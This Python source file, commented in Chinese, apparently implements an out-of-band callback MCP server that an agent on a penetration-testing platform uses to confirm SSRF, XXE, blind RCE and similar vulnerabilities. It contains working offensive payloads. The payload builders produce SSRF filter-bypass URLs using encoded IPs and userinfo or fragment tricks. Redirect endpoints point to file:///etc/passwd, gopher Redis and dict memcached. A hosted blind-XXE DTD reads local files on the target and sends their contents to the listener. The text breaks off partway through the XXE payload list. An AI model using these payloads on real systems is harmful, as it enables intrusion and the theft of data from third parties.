#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OOB MCP —— ARTEX 带外回连验证 MCP 服务器（纯 Python 标准库实现）

用途
----
给 agent 一套"发出去、等回来"的闭环能力，用来无损验证只能靠带外信号确认的漏洞：
SSRF、XXE、盲 RCE、盲 SQLi、SSTI、反序列化、Fastjson/JNDI、PDF/图片渲染器出网等。

为什么不用 interactsh
---------------------
本机无自有域名、53/UDP 未放行、80/443 已被占用，自建 interactsh 不可行；
接公共 OAST 集群（oast.pro）会把客户资产的回连数据送到第三方，交付场景不合规。
因此这里用「公网 IP + 端口 + 唯一 token」自建 HTTP 带外信道，数据全程不出本机。

设计要点
--------
1. 传输：MCP stdio，自适应「行分隔 JSON」与「Content-Length」两种帧（与 ARTEX 现有
   recon/nuclei/webshell MCP 一致）。stdout 只允许协议帧，日志一律写文件。
2. 收包：进程内 ThreadingHTTPServer 监听 OOB_PORTS；多实例并存时绑不上的实例自动
   降级为「只读库 + 等待」模式，不会互相抢端口。
3. 存储：SQLite（WAL），路径 OOB_DB。命中先落库再让 wait 返回，重启 MCP 不丢数据。
4. 信噪比：只有带 token 的请求才算「业务命中」入库；扫描器噪音只计数不入库。
5. 容量保护：单条 body 上限 64KB、单会话命中上限 500 条、默认保留 7 天。
   本机磁盘长期 80%，这几条是硬约束，不要放开。
"""

import json
import os
import random
import re
import socket
import sqlite3
import struct
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# ---------------------------------------------------------------------------
# 配置加载：环境变量 > oob.conf > 内置默认
# ---------------------------------------------------------------------------

CONF_PATH = os.environ.get("OOB_CONF") or "/opt/artex/data/oob/oob.conf"


def load_conf(path):
    """读 key=value 配置，只填环境里没有的键（环境变量优先级最高）。

    ARTEX 拉起 MCP 时环境里没有 HOME、也不方便改 artex.env（改 env 要重启主服务），
    所以把 PUBLIC_HOST 这类部署相关配置放独立文件，改完下次调用即生效。
    """
    try:
        with open(path, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, _, v = line.partition("=")
                k = k.strip()
                v = v.strip().strip('"').strip("'")
                if k and v and k not in os.environ:
                    os.environ[k] = v
    except FileNotFoundError:
        pass
    except Exception:
        pass


load_conf(CONF_PATH)

SERVER_NAME = "OOB"
SERVER_VERSION = "1.0.0"

LOG_PATH = os.environ.get("OOB_LOG", "/var/log/oob-mcp.log")
DB_PATH = os.environ.get("OOB_DB", "/opt/artex/data/oob/oob.db")

# 回连监听端口。默认取已放行且空闲的端口；可用 OOB_PORTS 覆盖（逗号分隔）
DEFAULT_PORTS = "8889,18666,18667"
PORTS = []
for _p in (os.environ.get("OOB_PORTS") or DEFAULT_PORTS).split(","):
    _p = _p.strip()
    if _p.isdigit() and 0 < int(_p) < 65536:
        PORTS.append(int(_p))
if not PORTS:
    PORTS = [8889]

# 对外公布的回连主机；留空则自动探测本机出口地址
PUBLIC_HOST = (os.environ.get("OOB_PUBLIC_HOST") or "").strip()

# 额外可用于载荷的泛解析域名后缀（这些域名的 A 记录就是本机 IP，无需自有域名）
WILDCARD_SUFFIXES = ["nip.io", "sslip.io"]

MAX_BODY = 64 * 1024            # 单条请求体上限
MAX_HEADERS = 60                # 单条请求最多记多少个头
MAX_HITS_PER_SESSION = 500      # 单会话命中上限，超出丢弃并计数
DEFAULT_WAIT = 60               # oob_wait 默认等待秒数
MAX_WAIT = 300


def _env_int(name, default, low=0):
    """读整型配置。填错了就用默认值——监听器不能因为一个拼写错误起不来。"""
    try:
        v = int(os.environ.get(name) or default)
    except (TypeError, ValueError):
        log_once_bad_env(name, default)
        return default
    return v if v >= low else default


def log_once_bad_env(name, default):
    # log() 还没定义，这里直接 stderr 打一行，不阻塞启动
    sys.stderr.write("[oob] 环境变量 %s 值非法，回退为 %s\n" % (name, default))


RETENTION_DAYS = _env_int("OOB_RETENTION_DAYS", 7)
RECORD_NOISE_COUNT = _env_int("OOB_RECORD_NOISE", 0)

SUPPORTED_PROTOCOLS = ("2024-11-05", "2025-03-26", "2025-06-18", "2025-11-25")
DEFAULT_PROTOCOL = "2025-06-18"

ERR_PARSE = -32700
ERR_INVALID_REQUEST = -32600
ERR_METHOD_NOT_FOUND = -32601
ERR_INVALID_PARAMS = -32602
ERR_INTERNAL = -32603

_log_lock = threading.Lock()


def log(msg):
    """运行日志写文件；写失败也不能影响主流程。"""
    line = "%s [%d] %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), os.getpid(), msg)
    try:
        with _log_lock:
            d = os.path.dirname(LOG_PATH)
            if d:
                os.makedirs(d, exist_ok=True)
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(line)
    except Exception:
        pass


# ---------------------------------------------------------------------------
# stdio 帧读写：自适应「行分隔 JSON」与「Content-Length + JSON」
# ---------------------------------------------------------------------------

class FramedReader:
    def __init__(self, stream):
        self.stream = stream
        self.mode = None

    def read_message(self):
        if self.mode == "line":
            return self._read_line()
        if self.mode == "header":
            return self._read_header_frame()
        return self._detect_and_read()

    def _read_line(self):
        while True:
            raw = self.stream.readline()
            if not raw:
                return None
            if raw.strip():
                return raw.decode("utf-8", "replace")

    def _detect_and_read(self):
        while True:
            raw = self.stream.readline()
            if not raw:
                return None
            stripped = raw.strip()
            if not stripped:
                continue
            if stripped.lower().startswith(b"content-length:"):
                self.mode = "header"
                log("帧格式判定: Content-Length 头模式")
                return self._read_header_frame(first_header=stripped)
            self.mode = "line"
            log("帧格式判定: 行分隔 JSON 模式")
            return raw.decode("utf-8", "replace")

    def _read_header_frame(self, first_header=None):
        length = None
        pending = first_header
        while True:
            if pending is not None:
                raw, pending = pending, None
            else:
                raw = self.stream.readline()
                if not raw:
                    return None
            stripped = raw.strip()
            if not stripped:
                if length is None:
                    continue
                break
            if stripped.lower().startswith(b"content-length:"):
                try:
                    length = int(stripped.split(b":", 1)[1].strip())
                except Exception:
                    length = None
        if not length or length <= 0:
            return ""
        buf = b""
        while len(buf) < length:
            chunk = self.stream.read(length - len(buf))
            if not chunk:
                break
            buf += chunk
        return buf.decode("utf-8", "replace")


class FramedWriter:
    def __init__(self, stream):
        self.stream = stream
        self.mode = "line"

    def sync(self, mode):
        if mode:
            self.mode = mode

    def send(self, obj):
        data = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        if self.mode == "header":
            frame = b"Content-Length: %d\r\n\r\n" % len(data) + data
        else:
            frame = data + b"\n"
        try:
            self.stream.write(frame)
            self.stream.flush()
        except (BrokenPipeError, ValueError):
            raise SystemExit(0)


# ---------------------------------------------------------------------------
# 工具函数
# ---------------------------------------------------------------------------

class ToolError(Exception):
    """工具执行失败，消息会原样返回给 agent。"""


def clamp(v, lo, hi):
    return max(lo, min(hi, v))


def as_int(value, default, lo, hi):
    try:
        n = int(value)
    except (TypeError, ValueError):
        try:
            n = int(float(value))
        except (TypeError, ValueError):
            n = default
    return clamp(n, lo, hi)


def as_bool(value, default):
    if value is None:
        return default
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return bool(value)
    s = str(value).strip().lower()
    if s in ("1", "true", "yes", "y", "on"):
        return True
    if s in ("0", "false", "no", "n", "off"):
        return False
    return default


def brief(text, limit=600):
    s = "" if text is None else str(text)
    s = s.replace("\r", "")
    if len(s) <= limit:
        return s
    return s[:limit] + "…(%d 字)" % len(s)


def now_ts():
    return time.time()


def port_alive(port, host="127.0.0.1", timeout=1.0):
    """本机端口是否有人接——用于判断收包是否由常驻监听器接管。"""
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


def fmt_ts(ts):
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(ts))


def detect_public_host():
    """探测本机对外地址：UDP connect 不实际发包，拿到的就是出口网卡地址。"""
    if PUBLIC_HOST:
        return PUBLIC_HOST
    for probe in (("8.8.8.8", 53), ("114.114.114.114", 53)):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.connect(probe)
                return s.getsockname()[0]
            finally:
                s.close()
        except Exception:
            continue
    try:
        return socket.gethostbyname(socket.gethostname())
    except Exception:
        return "127.0.0.1"


def ip_variants(ip):
    """生成同一 IP 的多种书写形式，用于绕过只做字符串匹配的弱校验。"""
    out = {"dotted": ip}
    try:
        packed = socket.inet_aton(ip)
    except OSError:
        return out
    dec = struct.unpack("!I", packed)[0]
    out["decimal"] = str(dec)
    out["hex"] = "0x%08x" % dec
    out["octal_dotted"] = ".".join("0%o" % b for b in packed)
    out["hex_dotted"] = ".".join("0x%02x" % b for b in packed)
    out["ipv6_mapped"] = "::ffff:%02x%02x:%02x%02x" % tuple(packed)
    return out


def is_private_ip(ip):
    try:
        parts = [int(x) for x in ip.split(".")]
    except Exception:
        return False
    if len(parts) != 4:
        return False
    a, b = parts[0], parts[1]
    if a == 10:
        return True
    if a == 172 and 16 <= b <= 31:
        return True
    if a == 192 and b == 168:
        return True
    if a == 127:
        return True
    if a == 169 and b == 254:
        return True
    if a == 100 and 64 <= b <= 127:
        return True
    return False


# ---------------------------------------------------------------------------
# 存储层
# ---------------------------------------------------------------------------

def db():
    d = os.path.dirname(DB_PATH)
    if d:
        os.makedirs(d, exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=10)
    conn.row_factory = sqlite3.Row
    try:
        conn.execute("PRAGMA journal_mode=WAL")
    except Exception:
        pass
    return conn


SCHEMA = """
CREATE TABLE IF NOT EXISTS sessions (
    id          TEXT PRIMARY KEY,
    token       TEXT NOT NULL,
    label       TEXT,
    note        TEXT,
    created_at  REAL NOT NULL,
    closed_at   REAL,
    extra_hosts TEXT
);
CREATE TABLE IF NOT EXISTS hits (
    id          INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id  TEXT NOT NULL,
    token       TEXT NOT NULL,
    variant     TEXT,
    ts          REAL NOT NULL,
    method      TEXT,
    scheme      TEXT,
    host        TEXT,
    path        TEXT,
    query       TEXT,
    remote_ip   TEXT,
    remote_port INTEGER,
    ua          TEXT,
    headers     TEXT,
    body        TEXT,
    body_len    INTEGER,
    truncated   INTEGER DEFAULT 0,
    origin      TEXT DEFAULT 'payload'
);
CREATE INDEX IF NOT EXISTS idx_hits_session ON hits(session_id, id);
CREATE INDEX IF NOT EXISTS idx_hits_ts ON hits(ts);
"""

def _migrate(conn):
    """给老库补 origin 列：sqlite 的 ADD COLUMN 没有 IF NOT EXISTS。"""
    try:
        cols = {r[1] for r in conn.execute("PRAGMA table_info(hits)").fetchall()}
        if "origin" not in cols:
            conn.execute("ALTER TABLE hits ADD COLUMN origin TEXT DEFAULT 'payload'")
            conn.commit()
        conn.execute("CREATE INDEX IF NOT EXISTS idx_hits_origin ON hits(origin, ts)")
        conn.commit()
    except Exception as e:
        log("迁移 origin 列失败: %s: %s" % (type(e).__name__, e))


_init_lock = threading.Lock()
_inited = False


def init_db():
    global _inited
    with _init_lock:
        if _inited:
            return
        conn = db()
        try:
            conn.executescript(SCHEMA)
            conn.commit()
            _migrate(conn)
        finally:
            conn.close()
        _inited = True
        log("数据库就绪: %s" % DB_PATH)


def new_token():
    return "".join(random.choice("0123456789abcdef") for _ in range(32))


def new_session_id():
    return "s" + "".join(random.choice("0123456789abcdef") for _ in range(7))


# ---------------------------------------------------------------------------
# 收包：HTTP 监听器
# ---------------------------------------------------------------------------

TOKEN_PATH_RE = re.compile(r"^/t/([0-9a-f]{8,64})(?:/([A-Za-z0-9_\-]{0,32}))?")

_listener_state = {
    "ports": [],        # 本进程成功绑定的端口
    "failed": [],       # 绑定失败的端口
    "noise": 0,         # 未带 token 的请求计数
    "total": 0,
    "started_at": None,
}


def record_hit(session_id, token, variant, method, host, path, query,
               remote_ip, remote_port, ua, headers, body, truncated, origin="payload"):
    """写一条命中；超限或异常都不得影响收包。"""
    try:
        conn = db()
        try:
            cnt = conn.execute(
                "SELECT COUNT(*) FROM hits WHERE session_id=?", (session_id,)
            ).fetchone()[0]
            if cnt >= MAX_HITS_PER_SESSION:
                return
            conn.execute(
                "INSERT INTO hits(session_id,token,variant,ts,method,scheme,host,path,"
                "query,remote_ip,remote_port,ua,headers,body,body_len,truncated,origin) "
                "VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (session_id, token, variant, now_ts(), method, "http", host, path,
                 query, remote_ip, remote_port, ua, headers, body,
                 len(body or ""), 1 if truncated else 0, origin),
            )
            conn.commit()
        finally:
            conn.close()
    except Exception as e:
        log("写命中失败: %s: %s" % (type(e).__name__, e))


# 外部来访记录上限与去重窗口：扫描器会重复打同一个路径，没必要每条都存。
MAX_EXTERNAL_HITS = 300
EXTERNAL_DEDUP_WINDOW = 600  # 秒


def record_external(method, host, path, query, remote_ip, remote_port, ua,
                    headers, body, truncated):
    """把「非本平台投递」的访问单独记下来，session_id 统一为 ext。"""
    try:
        conn = db()
        try:
            total = conn.execute(
                "SELECT COUNT(*) FROM hits WHERE origin='external'"
            ).fetchone()[0]
            if total >= MAX_EXTERNAL_HITS:
                # 滚动淘汰最旧的外部记录，给新来访腾位。原来的『达到上限直接丢弃』
                # 会让监听器饱和后对外部来访全聋（实测 300 条满后 24h+ 零新记录，
                # 连本机自测都不落库）。
                conn.execute(
                    "DELETE FROM hits WHERE id IN (SELECT id FROM hits "
                    "WHERE origin='external' ORDER BY ts ASC, id ASC LIMIT ?)",
                    (max(1, total - MAX_EXTERNAL_HITS + 10),),
                )
                conn.commit()
            dup = conn.execute(
                "SELECT 1 FROM hits WHERE origin='external' AND remote_ip=? AND path=? "
                "AND ts > ? LIMIT 1",
                (remote_ip, path, now_ts() - EXTERNAL_DEDUP_WINDOW),
            ).fetchone()
            if dup:
                return
        finally:
            conn.close()
        record_hit(session_id="ext", token="", variant=None, method=method, host=host,
                   path=path, query=query, remote_ip=remote_ip, remote_port=remote_port,
                   ua=ua, headers=headers, body=body, truncated=truncated,
                   origin="external")
    except Exception as e:
        log("写外部来访失败: %s: %s" % (type(e).__name__, e))


class OobHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "oob/1.0"

    def log_message(self, *a):
        pass

    def _collect(self):
        try:
            _listener_state["total"] += 1
            path, _, query = (self.path or "/").partition("?")
            qs = urllib.parse.parse_qs(query or "")

            # token 识别：路径 /t/<token>[/variant] 最优，其次 query，再次子域前缀
            token = None
            variant = None
            m = TOKEN_PATH_RE.match(path or "")
            if m:
                token = m.group(1)
                variant = m.group(2) or None
            if not token:
                for key in ("t", "token", "id"):
                    if qs.get(key):
                        cand = (qs[key][0] or "").strip()
                        if re.match(r"^[0-9a-f]{8,64}$", cand):
                            token = cand
                            break
            host_hdr = (self.headers.get("Host") or "").split(":")[0]
            if not token and host_hdr:
                first = host_hdr.split(".")[0] or ""
                if re.match(r"^[0-9a-f]{32}$", first):
                    token = first
            if not variant:
                for key in ("v", "tag", "variant"):
                    if qs.get(key):
                        variant = (qs[key][0] or "")[:32]
                        break

            # 读 body（超限即停止读取，避免被打爆磁盘）
            body = b""
            truncated = False
            try:
                cl = int(self.headers.get("Content-Length") or 0)
            except Exception:
                cl = 0
            if cl > 0:
                want = min(cl, MAX_BODY)
                try:
                    body = self.rfile.read(want)
                except Exception:
                    body = b""
                if cl > MAX_BODY:
                    truncated = True

            try:
                body_text = body.decode("utf-8", "replace")
            except Exception:
                body_text = repr(body[:2000])

            hdrs = {}
            try:
                for i, (k, v) in enumerate(self.headers.items()):
                    if i >= MAX_HEADERS:
                        break
                    hdrs[k] = v
            except Exception:
                pass

            if not token:
                _listener_state["noise"] += 1
                if RECORD_NOISE_COUNT:
                    log("噪音(无token): %s %s from %s UA=%s" % (
                        self.command, self.path, self.client_address[0],
                        brief(self.headers.get("User-Agent"), 80)))
                # 外部未知来访：别人扫到我们的 OOB 地址主动连进来。
                # 这类记录对值守很有价值（能看出监听器已被扫到），但要限量，
                # 否则一个扫描器就能把库刷爆。
                record_external(method=self.command, host=self.headers.get("Host") or "",
                                path=path, query=query,
                                remote_ip=self.client_address[0],
                                remote_port=self.client_address[1],
                                ua=self.headers.get("User-Agent") or "",
                                headers=json.dumps(hdrs, ensure_ascii=False),
                                body=body_text, truncated=truncated)
                return

            # token 必须存在于会话表，否则按噪音计（防止扫描器随机路径刷库）
            conn = db()
            try:
                row = conn.execute(
                    "SELECT id FROM sessions WHERE token=? AND closed_at IS NULL", (token,)
                ).fetchone()
            finally:
                conn.close()
            if not row:
                _listener_state["noise"] += 1
                # token 是我们的格式但会话已关闭/不存在：同样按外部来访记录
                record_external(method=self.command, host=self.headers.get("Host") or "",
                                path=path, query=query,
                                remote_ip=self.client_address[0],
                                remote_port=self.client_address[1],
                                ua=self.headers.get("User-Agent") or "",
                                headers=json.dumps(hdrs, ensure_ascii=False),
                                body=body_text, truncated=truncated)
                return

            record_hit(
                session_id=row["id"], token=token, variant=variant,
                method=self.command, host=self.headers.get("Host") or "",
                path=path, query=query,
                remote_ip=self.client_address[0], remote_port=self.client_address[1],
                ua=self.headers.get("User-Agent") or "",
                headers=json.dumps(hdrs, ensure_ascii=False),
                body=body_text, truncated=truncated,
            )
            log("命中 session=%s token=%s %s %s variant=%s from %s" % (
                row["id"], token[:8], self.command, brief(path, 80),
                variant, self.client_address[0]))
        except Exception as e:
            log("处理请求异常: %s: %s" % (type(e).__name__, e))

    def _redirect(self, location, code=302):
        try:
            self.send_response(code)
            self.send_header("Location", location)
            self.send_header("Content-Length", "0")
            self.send_header("Connection", "close")
            self.end_headers()
        except Exception:
            pass

    def _respond_cap(self, token, step):
        """能力探测端点：靠 302 链把回连方的行为特征自动逼出来，无需人工多次注入。

        cap_a1 → cap_a2 → cap_a3(401) → cap_a4(1MB)
        目标跟着走，就能观测到：是否跟随重定向、是否链式跟随、是否处理认证、是否接受大响应。
        """
        base = "/t/%s/cap_" % token
        try:
            if step == "a1":
                self._redirect(base + "a2")
            elif step == "a2":
                self._redirect(base + "a3")
            elif step == "a3":
                if self.headers.get("Authorization"):
                    self._redirect(base + "a4")
                else:
                    body = b"auth required"
                    self.send_response(401)
                    self.send_header("WWW-Authenticate", 'Basic realm="oob"')
                    self.send_header("Content-Type", "text/plain")
                    self.send_header("Content-Length", str(len(body)))
                    self.send_header("Connection", "close")
                    self.end_headers()
                    if self.command != "HEAD":
                        self.wfile.write(body)
            elif step == "a4":
                # 1MB 响应：观察对端是否愿意/能够整段接收
                body = b"A" * (1024 * 1024)
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Connection", "close")
                self.end_headers()
                if self.command != "HEAD":
                    try:
                        self.wfile.write(body)
                        self.wfile.flush()
                    except Exception:
                        pass
            elif step == "file":
                # 跨协议跃迁测试：file:// 不会回连，收不到属正常，需回显通道确认效果
                self._redirect("file:///etc/passwd")
            elif step == "gopher":
                self._redirect("gopher://127.0.0.1:6379/_PING")
            elif step == "dict":
                self._redirect("dict://127.0.0.1:11211/stats")
            else:
                self._redirect(base + "a1")
        except Exception as e:
            log("能力探测响应异常 step=%s: %s" % (step, e))

    def _respond_dtd(self, token):
        """托管盲 XXE 用的外部 DTD。

        解析器来取这个 DTD，本身就是 XXE 的直接证据（回连记录里能看到
        /xxe.dtd 这条命中）。DTD 里再把目标本地文件的内容通过回连 URL 外带出去，
        于是"盲 XXE"也能拿到文件内容，而不是只证明"能发起外部请求"。

        要读哪个文件由查询串 ?f= 指定（URL 编码的 file:// 地址），默认 /etc/passwd。
        """
        try:
            raw_qs = (self.path or "").partition("?")[2]
            qs = urllib.parse.parse_qs(raw_qs or "")
            file_target = (qs.get("f") or ["file:///etc/passwd"])[0]
            try:
                file_target = urllib.parse.unquote(file_target)
            except Exception:
                pass
            file_target = str(file_target)[:200]
            body = build_xxe_dtd(token, file_target).encode("utf-8", "replace")
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Connection", "close")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
                self.wfile.flush()
        except Exception as e:
            log("DTD 响应异常: %s: %s" % (type(e).__name__, e))

    def _respond(self):
        path = (self.path or "/").partition("?")[0]
        m = re.match(r"^/t/([0-9a-f]{8,64})/cap_(a[0-9]|file|gopher|dict)$", path)
        if m:
            self._respond_cap(m.group(1), m.group(2))
            return
        # 盲 XXE 外带：解析器来取我们托管的 DTD
        m = re.match(r"^/t/([0-9a-f]{8,64})/xxe\.dtd$", path)
        if m:
            self._respond_dtd(m.group(1))
            return
        try:
            payload = b"oob-ok"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Connection", "close")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(payload)
        except Exception:
            pass

    def _handle(self):
        self._collect()
        self._respond()

    do_GET = _handle
    do_POST = _handle
    do_HEAD = _handle
    do_PUT = _handle
    do_DELETE = _handle
    do_PATCH = _handle
    do_OPTIONS = _handle
    do_TRACE = _handle
    do_CONNECT = _handle


class OobServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def listener_ports():
    """返回 (端口列表, 提供方描述)。

    MCP 实例通常抢不到端口（已被 oob-listen.service 常驻占用），此时会降级为只读。
    降级不代表信道坏了——收包由常驻监听器负责，工具照常可用。这里必须如实区分，
    否则 agent 看到「无监听端口」会误判成带外信道失效。
    """
    if _listener_state["ports"]:
        return _listener_state["ports"], "本进程"
    alive = [p for p in PORTS if port_alive(p)]
    if alive:
        return alive, "常驻监听器 oob-listen"
    return [], "无"


def _bind_port(port):
    """尝试绑定一个端口，成功则起线程并登记。"""
    try:
        srv = OobServer(("0.0.0.0", port), OobHandler)
    except OSError as e:
        return e
    t = threading.Thread(target=srv.serve_forever, name="oob-%d" % port, daemon=True)
    t.start()
    _listener_state["ports"].append(port)
    log("监听已启动: 0.0.0.0:%d" % port)
    return None


def _reclaim_loop():
    """端口接管线程。

    多实例并存时，后启动的实例往往抢不到端口（前一个实例还占着），只能降级为只读。
    但前一个实例随其 worker 回收后端口会空出来 —— 如果没有这个循环，本进程就会
    永远停在「只读」状态，导致整个带外信道静默失效（已踩过一次）。
    """
    while True:
        time.sleep(15)
        failed = list(_listener_state["failed"])
        if not failed:
            continue
        still = []
        for port, _ in failed:
            err = _bind_port(port)
            if err is not None:
                if getattr(err, "errno", None) != 98:   # 98=EADDRINUSE，继续等
                    log("接管端口 %d 失败: %s" % (port, err))
                still.append((port, str(err)))
            else:
                log("已接管端口 %d（原占用者退出）" % port)
        _listener_state["failed"] = still


def start_listeners():
    """尽力绑定所有配置端口；已被同机其他实例占用则跳过，交给接管线程稍后重试。"""
    init_db()
    for port in PORTS:
        err = _bind_port(port)
        if err is not None:
            _listener_state["failed"].append((port, str(err)))
            log("端口 %d 绑定失败（可能被其他 MCP 实例占用）: %s" % (port, err))
    _listener_state["started_at"] = now_ts()
    threading.Thread(target=_reclaim_loop, name="oob-reclaim", daemon=True).start()
    # 清理过期数据
    try:
        conn = db()
        try:
            cutoff = now_ts() - RETENTION_DAYS * 86400
            n = conn.execute("DELETE FROM hits WHERE ts < ?", (cutoff,)).rowcount
            conn.execute("DELETE FROM sessions WHERE closed_at IS NOT NULL AND closed_at < ?",
                         (cutoff,))
            conn.commit()
            if n:
                log("清理过期命中 %d 条" % n)
        finally:
            conn.close()
    except Exception as e:
        log("清理过期数据失败: %s" % e)


# ---------------------------------------------------------------------------
# 载荷生成
# ---------------------------------------------------------------------------

def build_payloads(token, ports=None, extra_hosts=None, variant_set="full"):
    """
    生成同一 token 的一组回连载荷。每个变体带独立 tag，命中后能反查是哪个变体穿过去的。
    """
    host_base = detect_public_host()
    if not ports:
        _lp, _ = listener_ports()
        ports = _lp or PORTS
    port = ports[0] if ports else PORTS[0]
    items = []

    def add(name, url, note=""):
        tag = name.replace(" ", "_").replace("/", "-")[:24]
        items.append({
            "variant": name,
            "tag": tag,
            "url": url,
            "callback_url": url.replace("/t/%s" % token, "/t/%s/%s" % (token, tag)),
            "note": note,
        })

    deadline = "/t/%s" % token
    # 每个监听端口都出一条 baseline。监听器开多端口就是为了应对「目标只放行特定出站端口」，
    # 只给第一个端口等于其余端口白开。第一个端口沿用原名 baseline，不影响已按 variant 匹配的调用方。
    for _i, _p in enumerate(ports or PORTS):
        if _i == 0:
            add("baseline", "http://%s:%d%s" % (host_base, _p, deadline), "标准点分十进制 IP")
        else:
            add("baseline_%d" % _p, "http://%s:%d%s" % (host_base, _p, deadline),
                "备选端口 %d：目标只放行这个出站端口时用" % _p)

    if variant_set in ("full", "bypass"):
        v = ip_variants(host_base)
        if v.get("decimal"):
            add("decimal_ip", "http://%s:%d%s" % (v["decimal"], port, deadline),
                "整数形式 IP，绕过点分十进制黑名单")
        if v.get("hex"):
            add("hex_ip", "http://%s:%d%s" % (v["hex"], port, deadline),
                "十六进制 IP")
        if v.get("octal_dotted"):
            add("octal_ip", "http://%s:%d%s" % (v["octal_dotted"], port, deadline),
                "八进制点分 IP")
        if v.get("hex_dotted"):
            add("hex_dotted_ip", "http://%s:%d%s" % (v["hex_dotted"], port, deadline),
                "十六进制点分 IP")
        if v.get("ipv6_mapped"):
            add("ipv6_mapped", "http://[%s]:%d%s" % (v["ipv6_mapped"], port, deadline),
                "IPv6 映射地址")
        add("no_scheme", "%s:%d%s" % (host_base, port, deadline),
            "不带协议头，用于参数被拼进 URL 的场景")
        add("double_slash", "//%s:%d%s" % (host_base, port, deadline),
            "协议相对 URL")
        add("userinfo_bypass", "http://127.0.0.1@%s:%d%s" % (host_base, port, deadline),
            "userinfo 混淆：host 前插 127.0.0.1@，绕过只匹配 host 的弱校验")
        add("fragment_bypass", "http://%s:%d%s#@127.0.0.1" % (host_base, port, deadline),
            "片段符截断，绕过后缀匹配")
        add("query_bypass", "http://%s:%d%s?@127.0.0.1" % (host_base, port, deadline),
            "查询符截断")
        for suf in WILDCARD_SUFFIXES:
            add("wildcard_%s" % suf.replace(".", "_"),
                "http://%s.%s:%d%s" % (host_base, suf, port, deadline),
                "泛解析域名 %s，A 记录指向本机" % suf)

    for extra in (extra_hosts or []):
        extra = (extra or "").strip()
        if not extra:
            continue
        if "://" not in extra:
            extra = "http://" + extra
        base = extra.rstrip("/")
        add("custom:%s" % brief(base, 20), "%s%s" % (base, deadline), "自定义回连主机")

    return items


# ---------------------------------------------------------------------------
# 盲 XXE：载荷 + 监听器托管的 DTD
# ---------------------------------------------------------------------------
#
# 盲 XXE 有三种要区分开的形态（决定用哪条载荷）：
#   1) **有回显**：<!ENTITY xxe SYSTEM "file:///etc/passwd"> 直接把文件内容塞进响应。
#      这不是盲的，但往往是第一步试探（解析器允不允许外部实体一眼就知道）。
#   2) **盲 + 外带**：解析器不把内容吐在响应里，只在取外部 DTD 时才暴露能力。
#      经典手法：外部 DTD 里先 %file 读本地文件，再定义一个 exfil 实体，把 %file
#      的内容拼进一个 URL，解析器请求那个 URL 时文件内容就出现在我们收到的 query 里。
#      **DTD 必须由我们托管**（监听器提供 /t/<token>/xxe.dtd），否则无从外带。
#   3) **盲 + 只回连**：只证明"解析器会发起外部请求"，不外带数据。外部 DTD 被禁、
#      但允许参数实体时用这条。


def build_xxe_dtd(token, file_target="file:///etc/passwd", host=None, port=None):
    """生成托管给目标解析器的 DTD：读本地文件，并把内容通过回连 URL 外带出去。

    返回的 DTD 文本（注意 %file; 里的 % 是字面量，不是 Python 的格式化）：
        <!ENTITY % file SYSTEM "file:///etc/passwd">
        <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://.../exfil?d=%file;'>">
        %eval;
        %exfil;
    """
    host = host or detect_public_host()
    if not port:
        _lp, _ = listener_ports()
        ports = _lp or PORTS
        port = ports[0] if ports else 8889
    exfil = ("http://" + str(host) + ":" + str(port) + "/t/" + str(token)
             + "/exfil?d=%file;")
    # 注意实体类型：这里定义的是**通用实体** xxe（不带 %），文档体里的 &xxe; 才
    # 解析得动、才会去取那个 URL。写成 &#x25; exfil（参数实体）的话，文档体引用
    # 不到，解析器根本不会发起取文件的请求——外带链路整条断掉（实测踩过）。
    #
    # %file; 写在实体值里会在**读值时**展开 → 解析器当场去取本地文件、把内容
    # 填进这个 URL → 我们在回连的 query 里就拿到了文件内容。
    return (
        '<!ENTITY % file SYSTEM "' + str(file_target) + '">\n'
        '<!ENTITY % eval "<!ENTITY xxe SYSTEM \'' + exfil + '\'">\n'
        '%eval;\n'
    )


def build_xxe_payloads(token, file_target="file:///etc/passwd", ports=None,
                        variant_set="full"):
    """生成 XXE 载荷集合。返回的 item 多一个 body 字段（完整 XML 请求体）。"""
    host = detect_public_host()
    if not ports:
        _lp, _ = listener_ports()
        ports = _lp or PORTS
    port = ports[0] if ports else 8889
    base = "http://" + str(host) + ":" + str(port) + "/t/" + str(token)
    dtd_url = base + "/xxe.dtd?f=" + urllib.parse.quote(file_target, safe="")

    items = []

    def add(variant, body, note):
        items.append({
            "variant": variant,
            "tag": variant,
            "url": base + "/" + variant,
            "callback_url": base + "/" + variant,
            "body": body,
            "note": note,
        })

    if variant_set in ("full", "bypass"):
        add("xxe_blind_dtd",
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE xml [<!ENTITY % dtd SYSTEM "' + dtd_url + '">%dtd;]>\n'
            '<xml>&xxe;</xml>\n',
            "盲 XXE + 文件外带（首选）：解析器来取 DTD，DTD 读 " + str(file_target)
            + " 并把内容塞进回连 URL；我们在回连的 query 里拿到文件内容")
    add("xxe_inband",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE xml [<!ENTITY xxe SYSTEM "' + str(file_target) + '">]>\n'
